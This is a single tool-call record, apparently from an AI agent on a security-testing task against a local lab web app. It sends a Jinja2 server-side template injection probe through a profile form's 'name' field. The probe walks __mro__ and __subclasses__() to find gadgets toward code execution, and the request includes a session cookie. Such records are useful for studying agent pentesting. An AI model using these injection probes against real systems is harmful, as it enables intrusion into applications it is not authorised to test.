# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 测试subclasses()索引访问是否触发500以定位安全gadget边界

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 302表示该索引类可安全访问，500表示被拦截或越界","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"headers":"Cookie: session=eyJ1c2VyX2lkIjoxfQ.ahfb8A.R1SVp_FcgsEnztVJ9otyI9hCMVQ","method":"POST","post-params":"name={% if self.__class__.__mro__[1].__subclasses__()[0] %}{{1}}{% endif %}\u0026lastname=Doe\u0026email=john@example.com\u0026loan_amount=10000.0\u0026loan_term_months=60\u0026monthly_payment=212.47","redirect-times":0,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:32789/profile"},"human_readable_thought":"测试subclasses()索引访问是否触发500以定位安全gadget边界","identifier":"test_subclasses_index_access","next_movements":[]}
```

